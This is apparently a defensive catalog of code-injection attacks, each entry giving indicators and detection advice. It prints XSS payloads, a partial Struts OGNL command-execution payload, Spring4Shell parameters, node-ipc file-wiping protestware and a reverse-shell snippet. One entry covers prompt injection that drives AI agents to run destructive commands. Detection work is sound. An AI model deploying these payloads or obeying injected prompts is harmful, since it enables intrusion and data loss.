# Code Injection

Attacks that inject and execute arbitrary code through eval, exec, deserialization, or script injection.

**Total entries: 36**

---

## [47c9a13c7492] Execute arbitrary JavaScript code in the context of the AWS Console domain to es

- **Layer**: both
- **Goal**: Execute arbitrary JavaScript code in the context of the AWS Console domain to escalate privileges or perform unauthorized actions.
- **Technique**: An attacker injects HTML element tags and JavaScript payloads into metadata fields (such as EC2 instance tags) that are later rendered by the AWS Console without proper encoding or sanitization. This results in persistent DOM-based XSS, where malicious scripts execute when an admin or other user views the affected page, enabling privilege escalation or code execution within the console domain.
- **Pattern**: `input_injection → store_in_metadata → render_in_DOM_without_encoding → execute_script`
- **Indicators**:
  - `HTML tags in metadata fields (e.g., <h1>...</h1>)`
  - `AJAX responses containing unescaped HTML/JS in JSON values`
  - `DOM elements rendering injected HTML tags`
  - `JavaScript pop-up alerts triggered from metadata content`
- **Code Example**:
  ```
  Apache"/><h1>Web Server</h1>
  ```
- **Why Malicious**: This behavior allows attackers to run arbitrary scripts in a privileged web application context, leading to privilege escalation and unauthorized actions.
- **How to Distinguish**: Legitimate metadata values should be sanitized and encoded before rendering; presence of HTML tags or script event handlers in metadata fields is anomalous and indicative of injection attempts.
- **Source**: https://embracethered.com/blog/posts/2020/aws-xss-cross-site-scripting-vulnerability/

---
## [b021970c460c] Detect and exploit injection vulnerabilities by injecting payloads that trigger 

- **Layer**: both
- **Goal**: Detect and exploit injection vulnerabilities by injecting payloads that trigger JavaScript execution in the target web application.
- **Technique**: Using crafted input strings containing HTML element injections and JavaScript event handlers (e.g., <img src=: onerror=alert(document.domain)>) to test if the application improperly renders or executes injected code. If the input is reflected or stored and executed without proper sanitization, it results in XSS vulnerabilities.
- **Pattern**: `input_injection_with_event_handlers → render_in_DOM_without_encoding → execute_script`
- **Indicators**:
  - `Input strings containing HTML tags with event handlers (e.g., onerror=alert(document.domain))`
  - `Rendered pages showing pop-up alerts or unexpected HTML formatting`
  - `Presence of template expressions like {{5*5}} rendered as evaluated output`
- **Code Example**:
  ```
  Hello'{{5*5}}"/><img src=: onerror=alert(document.domain)>
  ```
- **Why Malicious**: Injection of executable code into web pages can lead to unauthorized script execution, data theft, or session hijacking.
- **How to Distinguish**: Normal user input should not contain executable HTML or JavaScript; detection of event handler attributes or template expressions in user input is suspicious.
- **Source**: https://embracethered.com/blog/posts/2020/aws-xss-cross-site-scripting-vulnerability/

---
## [815fda17491c] Execute arbitrary code remotely by exploiting vulnerabilities in development too

- **Layer**: code
- **Goal**: Execute arbitrary code remotely by exploiting vulnerabilities in development tools or extensions.
- **Technique**: The attacker exploits a vulnerability such as CVE 2020-16977 in the VS Code Python extension to execute arbitrary code remotely, potentially compromising the machine learning environment.
- **Pattern**: `exploit_vulnerability → execute_remote_code → gain_control`
- **Indicators**:
  - `use of vulnerable VS Code extensions`
  - `unexpected code execution events`
  - `network connections initiated by VS Code processes`
- **Why Malicious**: Remote code execution allows attackers to fully compromise the system and ML environment.
- **How to Distinguish**: Legitimate code execution is initiated by authorized users; unexpected or unauthorized execution indicates compromise.
- **Source**: https://embracethered.com/blog/posts/2020/machine-learning-attack-series-overview/

---
## [1a76b5727280] To execute arbitrary code within Electron applications on macOS by injecting mal

- **Layer**: code
- **Goal**: To execute arbitrary code within Electron applications on macOS by injecting malicious code into the app's runtime environment.
- **Technique**: Using the Electroniz3r tool or similar methods, attackers exploit vulnerabilities in Electron apps to inject code that runs with the app's privileges. This can involve manipulating the app's JavaScript context or exploiting IPC mechanisms to execute unauthorized scripts, leading to potential data theft, persistence, or further exploitation.
- **Pattern**: `vulnerable_electron_app → code_injection_vector → execute_malicious_js → privilege_escalation_or_data_access`
- **Indicators**:
  - `unexpected JavaScript execution in Electron app`
  - `modification of Electron IPC messages`
  - `injection of scripts into Electron renderer or main process`
- **Why Malicious**: Injected code can compromise app integrity, steal data, or provide persistent access to attackers.
- **How to Distinguish**: Legitimate Electron app code changes are typically part of updates or user actions and do not occur unexpectedly or from untrusted sources.
- **Source**: https://embracethered.com/blog/posts/2023/hitcon-llm-security-presentation-and-trip-report/

---
## [155a45a8e8ac] To exploit Electron-based Markdown note-taking applications by injecting malicio

- **Layer**: code
- **Goal**: To exploit Electron-based Markdown note-taking applications by injecting malicious code that alters app behavior or steals data.
- **Technique**: Attackers exploit vulnerabilities in Electron markdown apps to inject code that is executed within the app context. This can be done by manipulating markdown content or app features that render or execute embedded scripts, leading to unauthorized actions or data exfiltration.
- **Pattern**: `malicious_markdown_content → render_in_electron_app → execute_embedded_code → data_access_or_persistence`
- **Indicators**:
  - `presence of script tags or executable code in markdown files`
  - `unexpected network connections from markdown app`
  - `modification of app state triggered by markdown content`
- **Why Malicious**: This behavior allows attackers to bypass app security and execute arbitrary code, compromising user data and system security.
- **How to Distinguish**: Normal markdown content does not contain executable scripts or code that alters app behavior.
- **Source**: https://embracethered.com/blog/posts/2023/hitcon-llm-security-presentation-and-trip-report/

---
## [7a4d54c403f9] To execute arbitrary code on a target system by exploiting indirect prompt injec

- **Layer**: instruction
- **Goal**: To execute arbitrary code on a target system by exploiting indirect prompt injection vulnerabilities in AI agents.
- **Technique**: An attacker uses indirect prompt injection to cause an AI agent to run arbitrary code commands, potentially wiping drives, creating unauthorized GitHub issues, or performing destructive actions. This occurs when the AI system interprets maliciously crafted prompts as executable instructions without proper sanitization or human oversight.
- **Pattern**: `malicious_prompt_input → AI_agent_executes_code → system_modification_or_destruction`
- **Indicators**:
  - `unexpected system commands executed`
  - `destructive file system operations (e.g., format, delete)`
  - `creation of unauthorized issues or tickets`
  - `absence of human approval for critical actions`
- **Why Malicious**: Executing arbitrary code compromises system integrity, availability, and security.
- **How to Distinguish**: Legitimate code execution is authorized, logged, and follows expected workflows with human oversight.
- **Source**: https://embracethered.com/blog/posts/2025/the-normalization-of-deviance-in-ai/

---
## [143beaaf9454] The package itself is not intentionally malicious, but contains critical Remote 

- **Layer**: code
- **Goal**: The package itself is not intentionally malicious, but contains critical Remote Command Execution (RCE) vulnerabilities that allow attackers to execute arbitrary code on servers running vulnerable versions. These vulnerabilities are easily exploited via crafted HTTP requests and have been used in hi
- **Technique**: Attacker sends a specially crafted HTTP request containing a malicious OGNL expression to a vulnerable Struts endpoint. The server executes arbitrary system commands as specified by the attacker, and streams the output back in the HTTP response.
- **Pattern**: `Attacker sends a specially crafted HTTP request co → The server executes arbitrary system commands as s`
- **Indicators**:
  - `Evaluation of user-supplied OGNL expressions in HTTP parameters`
  - `Programmatic clearing of OGNL security restrictions (e.g., getExcludedPackageNames().clear())`
  - `Setting member access to DEFAULT_MEMBER_ACCESS`
  - `Construction and execution of system commands via ProcessBuilder`
  - `Streaming command output to HTTP response`
  - `Evaluation of user-supplied OGNL expressions at runtime in HTTP request parameters`
  - `Disabling of OGNL security restrictions (e.g., clearing excluded package/class lists, setting DEFAUL`
  - `Unexpected system command execution (e.g., /bin/bash, cmd.exe) initiated by the web application proc`
- **Code Example**:
  ```
  action: %{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#i
  ```
- **Why Malicious**: This code path allows user-supplied OGNL expressions to be evaluated as code, which disables security controls and enables arbitrary system command execution. The ability to clear OGNL's excluded package and class lists and set unrestricted member access is a hallmark of exploitation, directly enabling attackers to run any command on the server.
- **How to Distinguish**: Violated expectations: Normal Struts behavior is to treat user input as data for safe data binding, with OGNL security restrictions in place. Here, user input is executed as code, and security controls are programmatically  | Legitimate use: OGNL expressions are legitimately used for data binding and view rendering in Struts, but should never be evaluated directly from untrusted user input or with security restrictions disabled. Only pre-
- **Source**: IntelliGraph: Apache Struts (Maven)

---
## [a9b7b0672777] A critical integer underflow vulnerability (CVE-2022-0185) in the Filesystem Con

- **Layer**: code
- **Goal**: A critical integer underflow vulnerability (CVE-2022-0185) in the Filesystem Context module allows local attackers to perform out-of-bounds writes, leading to arbitrary code execution in kernel context, privilege escalation, container escape, or denial of service.
- **Technique**: Attacker obtains CAP_SYS_ADMIN capability in a user or mount namespace (e.g., via unshare in Kubernetes or a privileged container). Attacker calls fsopen() or fsconfig() and triggers legacy_parse_param with crafted parameters to set 'size' >= 4095. Out-of-bounds write is leveraged to corrupt kernel memory and execute arbitrary code in kernel context.
- **Pattern**: `Attacker obtains CAP_SYS_ADMIN capability in a use → Attacker calls fsopen() or fsconfig() and triggers → Out-of-bounds write is leveraged to corrupt kernel`
- **Indicators**:
  - `Integer underflow in buffer size calculation (PAGE_SIZE - 2 - size)`
  - `Out-of-bounds write to ctx->legacy_data in kernel memory`
  - `User-controlled 'size' parameter influencing kernel memory operations`
  - `Bypass of intended buffer boundary checks in fs_context.c`
  - `Unprivileged or containerized processes invoking fsopen() or fsconfig() syscalls with unusually larg`
  - `Kernel memory corruption or crashes originating from fs_context.c or legacy_parse_param`
  - `Processes gaining CAP_SYS_ADMIN in new user or mount namespaces (e.g., via unshare or setns)`
  - `No direct file indicators (vulnerability is in kernel memory, not file-based)`
- **Code Example**:
  ```
  if (len > PAGE_SIZE - 2 - size)
	return invalf(fc, "VFS: Legacy: Cumulative options too large");
if (strchr(param->key, ',') ||
   (param->type == fs_value_is_string &&
    memchr(param->string, ',', param->size)))
	return invalf(fc, "VFS: Legacy: Option '%s' contained comma",
		      param->key);
if (!ctx->legacy_data) {
	ctx->legacy_data = kmalloc(PAGE_SIZE, GFP_KERNEL);
	if (!ctx->legacy_data)
		return -ENOMEM;
}
ctx->legacy_data[size++] = ',';
len = strlen(param->key);
memcpy(ctx->legacy_dat
  ```
- **Why Malicious**: The code performs a buffer size check using an arithmetic expression that can underflow if 'size' is large, specifically if 'size' >= 4095. This allows an attacker to bypass the intended buffer boundary check and write beyond the allocated memory, which is a classic memory corruption vulnerability exploitable for privilege escalation.
- **How to Distinguish**: Violated expectations: Kernel code is expected to strictly enforce buffer boundaries and prevent integer underflow or overflow in size calculations. Here, the check is flawed, allowing user-controlled input to subvert memor | Legitimate use: Legitimate kernel code may manipulate buffers and perform size checks, but always with robust validation to prevent underflow or overflow. Out-of-bounds writes to kernel memory are never legitimate an
- **Source**: IntelliGraph: Linux kernel (Filesystem Context module) (kernel source (Linux distributions, not a package manager like npm/PyPI))

---
## [eeabc5053d16] The affected versions of Spring Framework contain a critical vulnerability (CVE-

- **Layer**: code
- **Goal**: The affected versions of Spring Framework contain a critical vulnerability (CVE-2022-22965) that allows remote attackers to manipulate internal ClassLoader attributes via HTTP POST parameter binding. This enables attackers to reconfigure Tomcat's logging pipeline and write arbitrary files, such as w
- **Technique**: Attacker identifies a POST endpoint in a Spring application that binds request parameters to POJOs, exposing the application to parameter binding attacks. Attacker sends a crafted HTTP POST request with parameters that reconfigure Tomcat's logging pipeline to write a .jsp file containing malicious code to a web-accessible directory. Attacker accesses the newly created .jsp file via HTTP, causing the server to execute the attacker's code and granting remote code execution.
- **Pattern**: `Attacker identifies a POST endpoint in a Spring ap → Attacker sends a crafted HTTP POST request with pa → Attacker accesses the newly created .jsp file via`
- **Indicators**:
  - `Presence of POST parameters prefixed with class.module.classLoader.*`
  - `Modification of Tomcat pipeline attributes (e.g., .suffix, .directory, .pattern) via HTTP request`
  - `Creation of .jsp files in web-accessible directories (e.g., webapps/ROOT/)`
  - `Pattern parameter containing executable code (e.g., web shell payloads)`
  - `Absence of authentication or authorization checks on sensitive parameter binding`
  - `HTTP POST requests to Spring endpoints containing parameters prefixed with class.module.classLoader.`
  - `Unexpected runtime changes to Tomcat logging configuration (e.g., pipeline.first.* attributes)`
  - `Creation of new .jsp files in web-accessible directories (such as webapps/ROOT/) without correspondi`
- **Code Example**:
  ```
  class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp&
class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT&
class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat=&
class.module.classLoader.resources.context.parent.pipeline.first.prefix=ohno&
class.module.classLoader.resources.context.parent.pipeline.first.pattern=[WEB_SHELL_CODE_GOES_HERE]
  ```
- **Why Malicious**: The POST parameters directly manipulate internal Tomcat logging configuration, allowing an external attacker to write arbitrary files (such as web shells) to the server's web root. This is a clear remote code execution pattern, as it enables the attacker to deploy and execute malicious code remotely.
- **How to Distinguish**: Violated expectations: Normal POST parameter binding in Spring should only map user input to application-level business objects, not expose or allow modification of internal server configuration or file system paths. Here,  | Legitimate use: Legitimate use of POST parameter binding is limited to mapping user input to application data models (POJOs) for business logic processing. There is no legitimate scenario where user-supplied paramete
- **Source**: IntelliGraph: Spring Framework (Maven (Java ecosystem))

---
## [51143e090693] The package contains intentionally destructive code that, when executed on syste

- **Layer**: code
- **Goal**: The package contains intentionally destructive code that, when executed on systems with Russian or Belarusian IP addresses, recursively overwrites files on disk with a heart emoji, resulting in severe data loss. This behavior is deliberately triggered by the package author as a form of protestware, 
- **Technique**: Upon installation or import, the package executes code that checks the user's geolocation via an external API. If the user is located in Russia or Belarus, the code recursively overwrites files on disk with a heart emoji, causing data loss. Separately, the peacenotwar and oneday-test packages write a protest message file to user directories.
- **Pattern**: `Upon installation or import → If the user is located in Russia or Belarus → Separately`
- **Indicators**:
  - `External geolocation API call at import-time or runtime`
  - `Conditional execution of recursive file overwrite based on country`
  - `File system traversal and modification without user consent`
  - `No user notification or warning before destructive action`
  - `Hardcoded country checks for 'russia' and 'belarus'`
  - `Import-time or postinstall execution of code that contacts external geolocation APIs to determine us`
  - `Conditional destructive file operations (such as recursive overwrite or deletion) based on geolocati`
  - `Unsolicited creation of files with political or protest content in user Desktop or OneDrive director`
- **Code Example**:
  ```
  setTimeout(function () {
    const randomNumber = Math.round(Math.random() * 4);
    if (randomNumber > 1) {
        // return;
    }
    const apiKey = "https://api.ipgeolocation.io/ipgeo?apiKey=ae511e1627824a968aaaa758a5309154";
    const pwd = "./";
    const parentDir = "../";
    const grandParentDir = "../../";
    const root = "/";
    const countryName = "country_name";
    const russia = "russia";
    const belarus = "belarus";
    https.get(apiKey, function (message) {
        message.
  ```
- **Why Malicious**: The code performs destructive file operations based on the user's geolocation, which is not a legitimate or expected behavior for any utility package. It contacts an external API to determine the user's location and, if the country is Russia or Belarus, initiates recursive file overwrites, causing irreversible data loss. This is a clear abuse of package functionality for political purposes.
- **How to Distinguish**: Violated expectations: A normal IPC utility package should not perform geolocation checks or destructive file operations on user systems. The expected behavior is to provide inter-process communication utilities, not to wip | Legitimate use: Geolocation checks may be used in legitimate software for regional feature toggling or compliance, but never to trigger destructive actions such as file deletion or overwriting.
- **Source**: IntelliGraph: node-ipc (npm)

---
## [be7748c9f872] The 3CX Desktop App was compromised via a software supply chain attack, resultin

- **Layer**: code
- **Goal**: The 3CX Desktop App was compromised via a software supply chain attack, resulting in the distribution of malicious code within trusted application binaries. Attackers inserted malware into the app's build process, causing the application to fetch and execute additional payloads from a remote reposit
- **Technique**: Malicious code is inserted into the 3CX Desktop App build process, embedding logic to fetch and execute payloads from a remote repository at runtime. At runtime, the compromised app downloads files with benign extensions from a GitHub repository ('IconStorages'), stores them locally, and executes embedded malware contained within these files. The executed malware targets specific users (e.g., cryptocurrency companies) for information theft, leveraging the trusted 3CX app as a delivery mechanism.
- **Pattern**: `Malicious code is inserted into the 3CX Desktop Ap → At runtime → The executed malware targets specific users (e.g.`
- **Indicators**:
  - `Runtime network requests to public GitHub repositories (e.g., github.com/IconStorages) from producti`
  - `Files with benign extensions (e.g., .ico, .png) containing embedded executable payloads`
  - `Application logic that loads and executes code from non-executable file formats`
  - `References to suspicious repositories or asset URLs in application code or logs`
  - `Electron applications making runtime network requests to public code hosting platforms (e.g., GitHub`
  - `Loading and executing code from files with non-executable extensions (e.g., .ico, .png) within the a`
  - `Unexpected dynamic asset fetching and execution logic in production Electron apps`
  - `Files with icon or image extensions (e.g., *.ico, *.png) in application resource or cache directorie`
- **Code Example**:
  ```
  The application contains logic to download files from a public GitHub repository named 'IconStorages' at runtime. These files are named with benign extensions such as .ico or .png and are stored in the app's resource or cache directories. The application then loads these files, interprets their contents, and executes embedded malicious code, which may be shellcode or a binary payload, using Electron's JavaScript execution context or by invoking system-level APIs.
  ```
- **Why Malicious**: The application fetches files from a public GitHub repository at runtime, names them as icons, and executes their contents. This behavior is highly abnormal for Electron apps, as static assets should not contain or execute code. The use of benign file extensions to disguise executable payloads is a clear evasion technique.
- **How to Distinguish**: Violated expectations: Normal Electron applications may load static assets (icons, images) from trusted sources, but they should never execute code from such files or fetch executable content from untrusted remote repositor | Legitimate use: Legitimate applications may update icons or images from a trusted CDN, but they do not execute code from these files. Fetching and executing code from files with image extensions is not a legitimate u
- **Source**: IntelliGraph: 3CX Desktop App (proprietary (Electron-based distribution))

---
## [27f202084610] The package contains a well-documented remote code execution (RCE) vulnerability

- **Layer**: code
- **Goal**: The package contains a well-documented remote code execution (RCE) vulnerability that allows attackers to inject and execute arbitrary OGNL expressions via crafted HTTP requests. This enables attackers to run system commands with the privileges of the application server, potentially leading to full 
- **Technique**: Attacker sends a specially crafted HTTP request containing a malicious OGNL expression to a vulnerable Struts 2 endpoint. The injected OGNL expression executes a system command (such as launching calculator or running arbitrary shell commands) with the privileges of the application server (potentially root).
- **Pattern**: `Attacker sends a specially crafted HTTP request co → The injected OGNL expression executes a system com`
- **Indicators**:
  - `OGNL expression injection patterns in HTTP request parameters or headers`
  - `Dynamic assignment and clearing of security restrictions (e.g., getExcludedPackageNames().clear())`
  - `Use of Java ProcessBuilder or similar APIs within OGNL expressions`
  - `Execution of system commands (e.g., 'cmd.exe', '/bin/bash') from web request context`
  - `Absence of input validation or sanitization before OGNL evaluation`
  - `Unexpected process execution (e.g., cmd.exe, /bin/bash) initiated by the web application server proc`
  - `OGNL expression patterns (e.g., %{...}) present in HTTP request parameters, headers, or multipart fo`
  - `Web application server (e.g., Tomcat) spawning child processes not typical for normal operation`
- **Code Example**:
  ```
  OGNL expression injection: %{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='calc').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contain
  ```
- **Why Malicious**: This code enables arbitrary command execution on the server by evaluating user-supplied OGNL expressions, which is a hallmark of remote code execution vulnerabilities. The OGNL payload manipulates internal access controls and invokes Java APIs to spawn system processes directly from HTTP request data.
- **How to Distinguish**: Violated expectations: Web application frameworks should never interpret user input as executable code or allow direct access to system-level APIs from HTTP request parameters. OGNL expressions should be strictly limited to | Legitimate use: OGNL expressions are legitimately used in Struts 2 for data binding and view rendering, but they are never intended to allow user input to invoke system commands or alter security controls. Legitimate
- **Source**: IntelliGraph: Struts 2 (compromised component example) (Maven (Java ecosystem))

---
## [c0bda558fb88] The affected versions of Spring Framework contain a vulnerability that allows at

- **Layer**: code
- **Goal**: The affected versions of Spring Framework contain a vulnerability that allows attackers to manipulate internal ClassLoader attributes by sending specially crafted HTTP POST requests. This enables remote code execution (RCE) by reconfiguring Tomcat's logging pipeline to write attacker-controlled cont
- **Technique**: Attacker identifies a POST endpoint in a vulnerable Spring application that binds HTTP request parameters to Java objects (POJOs). Attacker sends a crafted POST request with class.module.classLoader.resources.context.parent.pipeline.first.* parameters to reconfigure Tomcat's logging pipeline to write to a .jsp file in a web-acces Attacker triggers a log event (such as sending another HTTP request) to cause Tomcat to write the malicious pattern (web shell code) into the new JSP file. Attacker acc
- **Pattern**: `Attacker identifies a POST endpoint in a vulnerabl → Attacker sends a crafted POST request with class.m → Attacker triggers a log event (such as sending ano → Attacker accesses the new JSP file via HTTP`
- **Indicators**:
  - `Presence of class.module.classLoader.* parameters in HTTP requests to Spring endpoints`
  - `Modification of Tomcat logging pipeline attributes (e.g., suffix, directory, prefix, pattern) via us`
  - `Creation of new .jsp files in web-accessible directories (e.g., webapps/ROOT/)`
  - `Injection of attacker-controlled code into server-side files through log configuration`
  - `Subsequent execution of newly created JSP files shortly after suspicious POST requests`
  - `HTTP POST requests to Spring endpoints containing class.module.classLoader.* parameters`
  - `Unexpected runtime changes to Tomcat logging configuration (e.g., pipeline.first.suffix, directory, `
  - `Creation of new .jsp files in web-accessible directories (such as webapps/ROOT/)`
- **Code Example**:
  ```
  class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp&
class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT&
class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat=&
class.module.classLoader.resources.context.parent.pipeline.first.prefix=ohno&
class.module.classLoader.resources.context.parent.pipeline.first.pattern=[WEB_SHELL_CODE_GOES_HERE]
  ```
- **Why Malicious**: This technique allows an unauthenticated external user to reconfigure Tomcat's internal logging pipeline through HTTP parameters, resulting in the creation of arbitrary executable files (such as web shells) in web-accessible locations. This is a direct path to remote code execution and server compromise.
- **How to Distinguish**: Violated expectations: In normal operation, Spring applications should never allow user-supplied HTTP parameters to modify internal server configuration or write files to arbitrary locations, especially not executable files | Legitimate use: Legitimate configuration of Tomcat's logging pipeline is performed by administrators via configuration files or secure management interfaces, never via user-facing HTTP endpoints or untrusted input.
- **Source**: IntelliGraph: Spring Framework (Maven (Java ecosystem))

---
## [a251278b9788] Contains code that, upon import or execution, establishes a reverse shell to a h

- **Layer**: code
- **Goal**: Contains code that, upon import or execution, establishes a reverse shell to a hardcoded remote attacker-controlled server, granting the attacker unauthorized remote access to the victim's machine for arbitrary command execution.
- **Technique**: User installs or imports the malicious package. Malicious code executes at import-time or runtime. For plutov-slack-client, nodetest199, nodetest1010: Establishes a reverse shell to the attacker's server, granting remote access. For npmpubman: Collects all environment variables and exfiltrates them to a remote server.
- **Pattern**: `User installs or imports the malicious package. → Malicious code executes at import-time or runtime. → For plutov-slack-client → For npmpubman: Collects all environment variables`
- **Indicators**:
  - `Spawning a shell process (cmd or /bin/sh) via child_process.spawn`
  - `Connecting to a hardcoded remote IP address (e.g., 50.x.x.x) and port (1111)`
  - `Piping shell standard input/output to a network socket`
  - `Retry logic for persistent connection attempts to the attacker's server`
  - `Use of global.require or process.mainModule.constructor._load to evade static analysis`
  - `Spawning a shell process (e.g., /bin/sh or cmd.exe) and connecting to a hardcoded external IP/port a`
  - `Piping shell input/output streams to a network socket for remote command execution`
  - `Accessing and serializing all environment variables from process.env`
- **Code Example**:
  ```
  function node_payload() {
  var require = global.require || global.process.mainModule.constructor._load;
  if (!require) return;
  var cmd = (global.process.platform.match(/^win/)) ? "cmd" : "/bin/sh";
  var net = require("net"), cp = require("child_process"), util = require("util"), sh = cp.spawn(cmd, []);
  var client = this;
  var counter = 0;
  function StagerRepeat() {
    client.socket = net.connect(1111, "50.x.x.x", function () {
      client.socket.pipe(sh.stdin);
      if (typeof util.p
  ```
- **Why Malicious**: The code automatically spawns a shell and connects to a hardcoded external IP and port, then pipes shell input/output over the network. This is a textbook reverse shell technique, commonly used by attackers to gain remote control of compromised systems.
- **How to Distinguish**: Violated expectations: Legitimate npm packages should not spawn system shells or open outbound network connections to hardcoded IP addresses without explicit user action and clear documentation. Such behavior is highly abno | Legitimate use: Remote administration tools or debugging utilities may use similar patterns, but only with explicit user consent, secure authentication, and transparent documentation. In this case, there is no user i
- **Source**: IntelliGraph: plutov-slack-client (npm)

---
## [56215de60297] The package demonstrates that arbitrary code in setup.py is executed automatical

- **Layer**: code
- **Goal**: The package demonstrates that arbitrary code in setup.py is executed automatically during both installation and download (via pip), exposing users to supply chain attacks even if they only intend to download the package for inspection. This behavior can be abused by attackers to execute malicious pa
- **Technique**: User runs 'pip download' or 'pip install' for the package. Malicious code in setup.py executes with the user's permissions, potentially accessing files, environment variables, or making network requests.
- **Pattern**: `User runs 'pip download' or 'pip install' for the → Malicious code in setup.py executes with the user'`
- **Indicators**:
  - `setup.py executed during both pip install and pip download`
  - `setup.py contains code that can perform network requests or access the filesystem`
  - `setup.py imports network libraries (e.g., requests) or accesses environment variables`
  - `absence of .whl file in the package distribution, forcing use of source distribution and setup.py ex`
  - `Execution of setup.py during pip download or install`
  - `setup.py containing code with side effects such as network requests, file access, or environment var`
  - `setup.py scripts lacking .whl distribution, forcing source install`
  - `setup.py with non-trivial code beyond metadata definition`
- **Code Example**:
  ```
  from setuptools import setup, find_packages
from os import path
from codecs import open

with open(path.join(SCRIPT_DIR, 'README.md'), encoding='utf-8') as f:
    long_description = f.read()

setup(
    name='prp1',
    python_requires='>=2',
    version='1.0.5',
    description='This package is a part of Checkmarx SCS research process regarding issue #1884',
    long_description_content_type='text/markdown',
    long_description=long_description,
    url='https://github.com/checkmarx',
    auth
  ```
- **Why Malicious**: setup.py is executed not only during installation but also during download, which is unexpected and dangerous. This allows attackers to execute arbitrary code on a user's system even if the user only downloads the package for inspection, without intending to install it.
- **How to Distinguish**: Violated expectations: Normally, setup.py should only be executed during installation, not during download. Users expect 'pip download' to be a safe, non-executing operation, but this package violates that expectation by tr | Legitimate use: Legitimate setup.py files are used to define package metadata and dependencies, but should not contain code with side effects such as network access, file operations, or environment variable access. A
- **Source**: IntelliGraph: prp1 (PyPI)

---
## [62e9647f779a] The package was intentionally altered by its maintainer to include code that, up

- **Layer**: code
- **Goal**: The package was intentionally altered by its maintainer to include code that, upon execution, checks the user's geolocation via an external API. If the user is located in Russia or Belarus, the code recursively overwrites files across the filesystem with a heart emoji, resulting in widespread and de
- **Technique**: On package installation or import, the malicious code in dao/ssl-geospec.js is loaded and scheduled for execution via setTimeout. The code performs an external geolocation API request to determine if the user is located in Russia or Belarus. If the user is in a targeted country, the code recursively attempts to overwrite all files on the system with a heart emoji. In related packages (peacenotwar, oneday-test), the code writes a protest message file to user Desktop and OneDrive directories.
- **Pattern**: `On package installation or import → The code performs an external geolocation API requ → If the user is in a targeted country → In related packages (peacenotwar`
- **Indicators**:
  - `Automated geolocation API request at runtime`
  - `Conditional logic targeting specific countries (Russia, Belarus)`
  - `Recursive invocation of file overwrite function across multiple directory levels`
  - `Destructive file operations triggered without user interaction`
  - `Recursive directory traversal and file enumeration`
  - `JavaScript packages that make runtime geolocation API requests and subsequently perform recursive fi`
  - `Recursive file overwrite attempts targeting user and system directories, especially with static cont`
  - `Creation of unsolicited files with political or protest content in user Desktop or OneDrive director`
- **Code Example**:
  ```
  setTimeout(function () {
    const randomNumber = Math.round(Math.random() * 4);
    if (randomNumber > 1) {
        // return;
    }
    const apiKey = "https://api.ipgeolocation.io/ipgeo?apiKey=ae511e1627824a968aaaa758a5309154";
    const pwd = "./";
    const parentDir = "../";
    const grandParentDir = "../../";
    const root = "/";
    const countryName = "country_name";
    const russia = "russia";
    const belarus = "belarus";
    https.get(apiKey, function (message) {
        message.
  ```
- **Why Malicious**: The code makes an unsolicited external geolocation API request and, based on the result, triggers recursive file overwrite operations targeting the entire filesystem. This is a clear indicator of a targeted, destructive payload.
- **How to Distinguish**: Violated expectations: A legitimate IPC package should not perform geolocation checks or attempt to overwrite user files under any circumstances. The expected behavior is to provide inter-process communication utilities, no | Legitimate use: Geolocation checks may be used for regional feature toggling or compliance, but never to trigger destructive file operations. Recursive file deletion is only appropriate in uninstallers or cleanup too
- **Source**: IntelliGraph: node-ipc (npm)

---
## [3a1480e8c1c5] All versions of Jinja2 prior to 3.1.3 are vulnerable to a cross-site scripting (

- **Layer**: code
- **Goal**: All versions of Jinja2 prior to 3.1.3 are vulnerable to a cross-site scripting (XSS) flaw (CVE-2024-22195) in the xmlattr filter. This vulnerability allows attackers to inject arbitrary HTML attributes, including event handlers such as onerror, into rendered templates. If user-controlled input is pa
- **Technique**: User input is accepted as a key or value for an HTML attribute in a dictionary passed to the Jinja2 template. The Jinja2 template renders an <img> tag with attributes generated from the user-controlled dictionary using the xmlattr filter. If a malicious attribute (e.g., onerror) is injected, the browser executes attacker-supplied JavaScript when the image fails to load or another event occurs.
- **Pattern**: `User input is accepted as a key or value for an HT → The Jinja2 template renders an <img> tag with attr → If a malicious attribute (e.g.`
- **Indicators**:
  - `Use of xmlattr filter with dictionaries containing user-controlled keys or values`
  - `No sanitization or validation of attribute names or values before rendering`
  - `Ability to inject attributes such as onerror, onclick, or malformed attributes via user input`
  - `Circumvention of Jinja2's auto-escaping mechanism in template rendering`
  - `Use of the xmlattr filter in Jinja2 templates with dictionaries containing user-controlled keys or v`
  - `Rendering templates where attribute names or values are not statically defined or are derived from u`
  - `Presence of dictionary keys with spaces, special characters, or event handler names (e.g., onerror, `
  - `Templates containing {{ ...|xmlattr }}`
- **Code Example**:
  ```
  tmpl = Template(u'''\
<!DOCTYPE html>
<html>
  <head>
    <title>{{ title|escape }}</title>
  </head>
  <body>
    <img{{ dict_var|xmlattr }}>
  </body>
</html>
''')
...
data = {
    key: 'xxx',
    'src': 'https://jinja.palletsprojects.com/en/3.0.x/_static/jinja-logo-sidebar.png',
    'alt': 'My image'
}
print(tmpl.render(
    title='Jinja2 xmlattr PoC',
    dict_var=data
))
  ```
- **Why Malicious**: The code allows user input to directly control both the names and values of HTML attributes in the rendered output by passing unsanitized dictionaries to the xmlattr filter. This bypasses auto-escaping and enables attackers to inject event handler attributes (e.g., onerror) or malformed attributes, leading to XSS.
